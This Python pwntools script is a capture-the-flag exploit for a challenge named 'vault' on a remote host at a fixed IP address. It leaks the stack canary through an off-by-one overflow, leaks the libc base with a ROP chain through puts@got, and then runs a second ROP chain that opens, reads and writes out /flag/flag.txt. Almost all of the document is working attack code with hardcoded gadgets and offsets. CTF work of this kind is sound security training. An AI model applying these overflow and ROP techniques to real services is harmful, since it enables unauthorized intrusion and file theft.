#!/usr/bin/env python3
"""PWN#001 "vault" -- remote exploit (169.58.126.107:5000).

Vulnerability
-------------
vuln() reads 0x49 bytes into a 0x48-byte stack buffer and then puts() it, so
the 73rd byte overwrites the canary's NUL LSB and leaks the remaining canary
bytes (and main's saved rbp).  It then reads 0x100 bytes into the same buffer:
a full stack overflow.

Remote binary (non-PIE) differs from the handout.  Recovered by dumping .text
through a puts/printf arbitrary-read primitive:
    vuln        = 0x401453
    puts@plt    = 0x401040
    printf@plt  = 0x401060
    read@plt    = 0x401070
    gadget      = 0x4012e0   (pop rax ; xchg rdi, rax ; ret)
    puts@got    = 0x403fc0
    "/flag/flag.txt" = 0x404060
main() installs a seccomp filter that kills only execve/execveat; all other
syscalls (open/openat/read/write) are allowed.  So instead of system("/bin/sh")
we do an ORW chain with the provided libc (Debian GLIBC 2.42-13).

Stage 1: message overflow -> puts(puts@got) -> return to vuln()
Stage 2: message overflow -> open("/flag/flag.txt"); read(fd,...); write(1,...)
"""
import re
import sys
import time

from pwn import context, log, p64, remote, u64

context.log_level = "error"
HOST, PORT = "169.58.126.107", 5000

# ---- remote binary (non-PIE) ----
VULN      = 0x401453
PUTS_PLT  = 0x401040
PUTS_GOT  = 0x403fc0
GADGET    = 0x4012e0      # pop rax ; xchg rdi, rax ; ret
FLAG_PATH = 0x404060      # "/flag/flag.txt"
BUF       = 0x404100      # writable .bss page
OPEN_FD   = 5             # first free fd in the remote wrapper

# ---- provided libc (fingerprinted: puts low12 0x060, main-ret low12 0xf75) ----
LIBC_PUTS  = 0x82060
LIBC_OPEN  = 0x106b10
LIBC_READ  = 0x1072b0
LIBC_WRITE = 0x107d10
POP_RDI    = 0x2a9b7
POP_RSI    = 0x29e29
POP_RDX    = 0x96372
RET        = 0x2846b


def leak_canary(io, timeout=4):
    io.recvuntil(b"Enter your name: ", timeout=timeout)
    io.send(b"A" * 72 + b"\x41")
    io.recvuntil(b"Hello, ", timeout=timeout)
    d = io.recvline(timeout=timeout)
    if len(d) < 86:                      # canary byte was 0x00 -> truncated
        raise ValueError(f"short leak len={len(d)}")
    canary = b"\x00" + d[73:80]
    M = u64(d[80:86].ljust(8, b"\x00"))
    return canary, M


def exploit_once():
    io = remote(HOST, PORT, timeout=6)
    try:
        # ---------- stage 1: leak libc base ----------
        canary, M = leak_canary(io)
        log.info(f"canary={canary.hex()} main_rbp={M:#x}")
        io.recvuntil(b"Leave a message for the vault keeper: ", timeout=4)
        chain1 = p64(GADGET) + p64(PUTS_GOT) + p64(PUTS_PLT) + p64(VULN)
        io.send(b"B" * 72 + canary + b"C" * 8 + chain1)
        io.recvuntil(b"Message received.\n", timeout=4)
        raw = io.recv(6, timeout=4)
        if len(raw) < 6:
            raise ValueError(f"short libc leak {raw!r}")
        libc = u64(raw.ljust(8, b"\x00")) - LIBC_PUTS
        if libc % 0x1000:
            raise ValueError(f"libc base not page-aligned: {libc:#x}")
        log.info(f"puts@libc={u64(raw.ljust(8, b'\x00')):#x} base={libc:#x}")

        # ---------- stage 2: ORW ----------
        canary2, _ = leak_canary(io)      # same canary, fresh frame
        io.recvuntil(b"Leave a message for the vault keeper: ", timeout=4)
        rdi = libc + POP_RDI
        rsi = libc + POP_RSI
        rdx = libc + POP_RDX
        ret = libc + RET
        chain2 = b"".join([
            p64(ret),                                  # align stack for libc
            p64(rdi), p64(FLAG_PATH),
            p64(rsi), p64(0),
            p64(libc + LIBC_OPEN),                     # open("/flag/flag.txt", O_RDONLY)
            p64(rdi), p64(OPEN_FD),
            p64(rsi), p64(BUF),
            p64(rdx), p64(0x100),
            p64(libc + LIBC_READ),                     # read(fd, BUF, 0x100)
            p64(rdi), p64(1),
            p64(rsi), p64(BUF),
            p64(rdx), p64(0x100),
            p64(libc + LIBC_WRITE),                    # write(1, BUF, 0x100)
        ])
        payload2 = b"D" * 72 + canary2 + b"E" * 8 + chain2
        assert len(payload2) <= 0x100, len(payload2)
        io.send(payload2)
        out = io.recvrepeat(3)
        return out
    finally:
        io.close()


def main():
    for attempt in range(1, 9):
        try:
            out = exploit_once()
        except Exception as e:
            log.warning(f"attempt {attempt}: {e}")
            time.sleep(0.2)
            continue
        m = re.search(rb"CTF\{[^}]*\}|MPTC\{[^}]*\}|[A-Za-z0-9_]+\{[^}]{4,}\}", out)
        if m:
            print(f"[+] FLAG: {m.group(0).decode()}")
            return 0
        log.warning(f"attempt {attempt}: no flag in output {out[:120]!r}")
    print("[-] exploit failed")
    return 1


if __name__ == "__main__":
    sys.exit(main())
